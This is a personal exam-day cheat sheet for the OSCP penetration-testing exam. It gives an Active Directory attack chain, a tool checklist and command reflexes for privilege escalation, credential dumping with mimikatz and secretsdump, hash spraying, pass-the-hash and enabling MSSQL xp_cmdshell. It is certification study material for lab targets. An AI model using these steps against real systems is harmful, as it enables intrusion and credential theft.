# OSCP Exam-Day Brief — May 7

One page. Read this morning-of, then again after the briefing window. Don't try to learn anything new today.

---

## The mental model (memorize this exact sentence)

> Every machine gives you credentials. Every set of credentials opens the next machine. If I'm stuck, I haven't dumped hard enough.

`Enum fast → creds first → privesc checklist → dump/reuse → pivot → repeat`

---

## Tonight (May 6)

- Pre-stage tools in one folder, `~/oscp-tools/`:
  `PrintSpoofer64.exe`, `nc64.exe`, `SigmaPotato.exe`, `GodPotato-NET4.exe`, `mimikatz.exe`, `winPEAS.exe`, `PowerUp.ps1`, `accesschk.exe`, `agent.exe` (ligolo), `linpeas.sh`, `pspy64`, `chisel`.
- Confirm: `evil-winrm`, `nxc`, `impacket-*`, `hashcat`, `john`, `ffuf`, `feroxbuster`, `enum4linux-ng`, `kerbrute`, `bloodhound-python`, `sqlmap`, `xfreerdp3`, `proxychains4`.
- Pre-pull wordlists: `rockyou.txt`, `xato-net-10-million-usernames.txt`, `raft-medium-words.txt`, `seclists snmp common-snmp-community-strings.txt`.
- Test ligolo proxy + tuntap once. Confirm `sudo sysctl -w net.ipv4.ip_forward=1` works without password prompt issues.
- Set up note template (Obsidian or markdown): one folder per machine with subsections Ports / Creds / Access / PrivEsc / Proof / Screenshots.
- Sleep 7+ hours. No new techniques tonight.

---

## First 60 minutes (non-negotiable)

```text
0–10 min   Start sudo nmap -sV -p- --min-rate 5000 on EVERY target in parallel.
           Open a per-machine note file. Set timer.
10–25 min  AD set: evil-winrm in with given creds → whoami /priv → upload PS+nc → PrintSpoofer → SYSTEM.
           Standalones: triage scan results. Star the credential-friendly ones.
25–45 min  AD: triad dump on MS01 (lsassy + secretsdump + mimikatz).
           Check PSReadLine + windows.old + putty registry. Run Kerberoast.
           Standalones: commit one chain on highest-probability box.
45–60 min  Bring up Ligolo. Route 10.10.x.0/24. Internal nmap -sT -Pn.
           Hash + password spray internal hosts with --continue-on-success.
           Decision checkpoint: continue, rotate, or pivot.
```

---

## The OSCP AD spine (your A/B/C labs are the same skeleton)

```text
given creds → evil-winrm MS01
  → SeImpersonate + PrintSpoofer → SYSTEM
    → triad dump (lsassy + secretsdump + mimikatz)
      → check PSReadLine, windows.old, putty registry, port 1433
        → Ligolo + route + autoroute (or manual ip route add)
          → spray internal: nxc winrm 10.10.x.140 10.10.x.142 -u users.txt -H hashes.txt --continue-on-success
            → MS02 via ONE of: (a) windows.old SAM, (b) MSSQL xp_cmdshell, (c) lsassy with sprayed creds
              → PTH: evil-winrm -i DC01 -u administrator -H <hash> → proof.txt
```

This 8-step chain is the most predictable points block in your exam. Do not deviate.

---

## Hard rules

Abandon a path if:
1. 45 min with no new artifact (cred, shell, hash, user list, writable path).
2. 30 min on one exploit with no other independent option.
3. Two iterations of the same tool with no new hypothesis.
4. Still in "generic enum" after focused service checks.

Before abandoning, write a 3-line resume note: what tested, why failed, exact resume trigger.

When stuck, you may only choose ONE of:
- rotate machine
- pivot tunnel
- credential replay everywhere

That's it. No exotic techniques today.

---

## Always-run reflexes

| When | Reflex |
|------|--------|
| First shell on Linux | 10-cmd routine: id, uname -a, sudo -l, find -perm -4000, getcap -r /, grep pass /var/www /opt /etc, crontab -l, /etc/cron*, ps aux \| grep root, groups |
| First shell on Windows | whoami /priv, AlwaysInstallElevated regs, wmic service, schtasks, dir /s *pass*, PSReadLine path, windows.old dir, putty reg, winPEAS |
| Got SeImpersonate | PrintSpoofer → SigmaPotato → GodPotato (one will work) |
| Got NTLM hash | nxc winrm/smb -H spray every host with --continue-on-success |
| Got domain user | impacket-GetUserSPNs -request, GetNPUsers, nxc smb --users --groups --shares |
| Got domain admin hash | impacket-secretsdump -just-dc → krbtgt → done |
| Need pivot | Ligolo: ip_forward=1, ip route add, nmap -sT -Pn |
| MSSQL with creds | mssqlclient -windows-auth → sp_configure xp_cmdshell → curl payload → PrintSpoofer |
| UDP 161 | hydra snmp → snmpwalk -c public IP NET-SNMP-EXTEND-MIB::nsExtendObjects |
| FTP open | anonymous → exiftool PDFs → user-as-pass hydra |
| /.git/ exposed | wget -r → git log → git show |
| Backup zip | zip2john → john → grep config files for passwords |

---

## "If common path fails" instant fallbacks

- **Web has nothing** → bigger wordlist, vhost brute, check JS for endpoints, default creds for the framework.
- **MS01 has no SeImpersonate** → AlwaysInstallElevated → PowerUp → accesschk weak service perms → windows.old → putty reg.
- **Triad dump empty** → `nxc -M lsassy --local-auth`, reg save SAM/SYSTEM, PSReadLine.
- **Ligolo dead** → `sudo sysctl -w net.ipv4.ip_forward=1`, `sudo ip route add 10.10.x.0/24 dev ligolo`, restart agent with `-ignore-cert`.
- **Hash spray no hits** → rebuild users.txt from secretsdump (don't forget service accts), try `--local-auth`, try wmiexec/psexec instead of winrm.
- **MSSQL connect refuses** → add `-windows-auth`, try `-hashes :NTHASH`, confirm port through ligolo with `-sT -Pn`.
- **Nothing works on a box** → walk away for 30 min, work another box, come back fresh.

---

## Proof collection (do this immediately, every time)

### Linux

```bash
id; hostname; ip a | grep inet; cat /root/proof.txt 2>/dev/null || cat /home/*/local.txt
```

### Windows

```cmd
whoami & hostname & ipconfig /all | findstr IPv4 & type C:\Users\Administrator\Desktop\proof.txt 2>nul & type C:\Users\*\Desktop\local.txt 2>nul
```

Single screenshot per flag. Filename `<host>_<flag>.png`. Save in `~/oscp-exam/screenshots/`.

For AD: capture proof on all three (MS01 local.txt, MS02 local.txt, DC01 proof.txt) — three screenshots, one shell each.

---

## Anti-tilt protocol (use it)

When frustrated:
1. Stop typing. 30 seconds. Hands off keyboard.
2. Read your last successful artifact aloud.
3. Ask: "What changed since last progress?"
4. Pick ONE: rotate, pivot, or replay creds.
5. Restart the 45-minute timer. Go.

When too tired:
- 10-minute walk. Eat something. Drink water. No screens.
- Return and re-read this brief, top to bottom.

---

## What NOT to do tomorrow

- Do NOT try to learn NTLM relay, golden tickets, BOF, or LD_PRELOAD on exam day.
- Do NOT skip enum to chase a flashy CVE.
- Do NOT spend more than 45 min on any single hypothesis.
- Do NOT forget to take screenshots IMMEDIATELY after each flag (not "later").
- Do NOT skip the AD set — it has the highest points/hour ratio in your prep data.
- Do NOT use `-sS` or masscan through a Ligolo tunnel. `-sT -Pn` only.
- Do NOT panic if one standalone is a black box. Pivot. The exam grades total points, not per-machine.

---

## You're prepared

You've completed challenge labs (Aero, Crystal, Hermes, Kiero, Berlin, Gust, Pascha, Frankfurt, Charlie, Laser, Poseidon, Zeus, OSCP A/B/C), HTB Linux, HTB Windows, HTB AD (Forest, Sauna, Monte, Timelapse, Return, Flight, Cicada, Escape, Blackfield, Active, Administrator), and a wide PG practice set. The patterns repeat. Trust the muscle memory.

`Enum fast → creds first → privesc checklist → dump/reuse → pivot → repeat`

Go win it.
